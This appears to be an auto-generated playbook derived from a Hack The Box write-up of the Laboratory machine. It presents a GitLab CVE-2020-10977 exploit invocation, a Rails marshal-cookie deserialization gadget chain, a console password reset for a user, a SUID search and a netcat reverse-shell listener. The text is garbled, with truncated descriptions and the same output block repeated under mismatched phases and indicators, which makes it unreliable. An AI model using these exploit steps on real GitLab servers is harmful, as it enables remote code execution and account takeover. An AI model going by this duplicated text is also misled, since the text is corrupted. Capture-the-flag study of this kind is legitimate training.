# LABORATORY | Kaosam

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5C1D1F8001B4514E`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Laboratory/Kaosam-Laboratory.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Laboratory/Kaosam-Laboratory.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Port scanning results: If you go to the browser the redirect to https://laboratory.htb fails. We must therefore insert laboratory.htb among the hosts, modifying the /etc/hosts file, inserting the following string: So, if you proceed this time you will be redirected to the following website: If we analyze the HTTPS certificate with the browser, we notice the presence of an alternative DNS such as git.laboratory.htb: After adding this address (/etc/hosts) to the hosts, we are taken to another site: You can try registering a new user. However, you must use an email with the domain of the machine, otherwise the application does not accept emails from other domains: After registration an automati

## Concept

Port scanning results: If you go to the browser the redirect to https://laboratory.htb fails. We must therefore insert laboratory.htb among the hosts, modifying the /etc/hosts file, inserting the following string: So, if you proceed this time you will be redirected to the following website: If we analyze the HTTPS certificate with the browser, we notice the presence of an alternative DNS such as git.laboratory.htb: After adding this address (/etc/hosts) to the hosts, we are taken to another site: You can try registering a new user. However, you must use an email with the domain of the machine, otherwise the application does not accept emails from other domains: After registration an automati

## Objective

Reproduce the documented solution for LABORATORY | Kaosam and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- https://www.hackthebox.eu/home/users/profile/149676
- https://www.hackthebox.eu/home/users/profile/149676 (command 2)
- https://www.hackthebox.eu/home/users/profile/149676 (command 3)

## Tools

curl, wget, netcat, python, file, ltrace, git, docker

## Phases

### analysis: https://www.hackthebox.eu/home/users/profile/149676

Port scanning results: If you go to the browser the redirect to https://laboratory.htb fails. We must therefore insert laboratory.htb among the hosts, modifying the /etc/hosts file, inserting the following string: So, if you proceed this time you will be redirected to the following website: If we analyze the HTTPS certificate with the browser, we notice the presence of an alternative DNS such as git.laboratory.htb: After adding this address (/etc/hosts) to the hosts, we are taken to another site

```bash
python3 cve_2020_10977.py https://git.laboratory.htb Kaosam password
```

**Expected:** {target_ip} laboratory.htb
...
3231f54b33e0c1ce998113c083528460153b19542a70173b4458a21e845ffa33cc45ca74
...
86fc8ebb6b2727cc02feea4c3adbe2cc7b65003510e4031e164137b3
...
gitlab-ctl restart
...
gitlab-rails console
...
request = ActionDispatch::Request.new(Rails.application.env_config)
...
request.env["action_dispatch.cookies_serializer"] = :marshal
cookies = request.cookie_jar
...
erb = ERB.new("")
...
depr =
ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy.new(erb,
:result, "@result", ActiveSupport::Deprecation.new)
...
cookies.signed[:cookie] = depr
...
puts cookies[:cookie]
...
gitlab-rails console
user = User.find_by(username: "dexter")
user.password = <REDACTED_SECRET>'
user.password_confirmation = 'password'
user.save!
...
find / -perm -u=s -type f 2>/dev/null
...
/usr/local/bin/docker-security

### analysis: https://www.hackthebox.eu/home/users/profile/149676 (command 2)

Port scanning results: If you go to the browser the redirect to https://laboratory.htb fails. We must therefore insert laboratory.htb among the hosts, modifying the /etc/hosts file, inserting the following string: So, if you proceed this time you will be redirected to the following website: If we analyze the HTTPS certificate with the browser, we notice the presence of an alternative DNS such as git.laboratory.htb: After adding this address (/etc/hosts) to the hosts, we are taken to another site

```bash
python -m SimpleHTTPServer
```

**Expected:** {target_ip} laboratory.htb
...
3231f54b33e0c1ce998113c083528460153b19542a70173b4458a21e845ffa33cc45ca74
...
86fc8ebb6b2727cc02feea4c3adbe2cc7b65003510e4031e164137b3
...
gitlab-ctl restart
...
gitlab-rails console
...
request = ActionDispatch::Request.new(Rails.application.env_config)
...
request.env["action_dispatch.cookies_serializer"] = :marshal
cookies = request.cookie_jar
...
erb = ERB.new("")
...
depr =
ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy.new(erb,
:result, "@result", ActiveSupport::Deprecation.new)
...
cookies.signed[:cookie] = depr
...
puts cookies[:cookie]
...
gitlab-rails console
user = User.find_by(username: "dexter")
user.password = <REDACTED_SECRET>'
user.password_confirmation = 'password'
user.save!
...
find / -perm -u=s -type f 2>/dev/null
...
/usr/local/bin/docker-security

### analysis: https://www.hackthebox.eu/home/users/profile/149676 (command 3)

Port scanning results: If you go to the browser the redirect to https://laboratory.htb fails. We must therefore insert laboratory.htb among the hosts, modifying the /etc/hosts file, inserting the following string: So, if you proceed this time you will be redirected to the following website: If we analyze the HTTPS certificate with the browser, we notice the presence of an alternative DNS such as git.laboratory.htb: After adding this address (/etc/hosts) to the hosts, we are taken to another site

```bash
nc -lvp 4444
```

**Expected:** {target_ip} laboratory.htb
...
3231f54b33e0c1ce998113c083528460153b19542a70173b4458a21e845ffa33cc45ca74
...
86fc8ebb6b2727cc02feea4c3adbe2cc7b65003510e4031e164137b3
...
gitlab-ctl restart
...
gitlab-rails console
...
request = ActionDispatch::Request.new(Rails.application.env_config)
...
request.env["action_dispatch.cookies_serializer"] = :marshal
cookies = request.cookie_jar
...
erb = ERB.new("")
...
depr =
ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy.new(erb,
:result, "@result", ActiveSupport::Deprecation.new)
...
cookies.signed[:cookie] = depr
...
puts cookies[:cookie]
...
gitlab-rails console
user = User.find_by(username: "dexter")
user.password = <REDACTED_SECRET>'
user.password_confirmation = 'password'
user.save!
...
find / -perm -u=s -type f 2>/dev/null
...
/usr/local/bin/docker-security

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Laboratory/Kaosam-Laboratory.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Laboratory/Kaosam-Laboratory.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
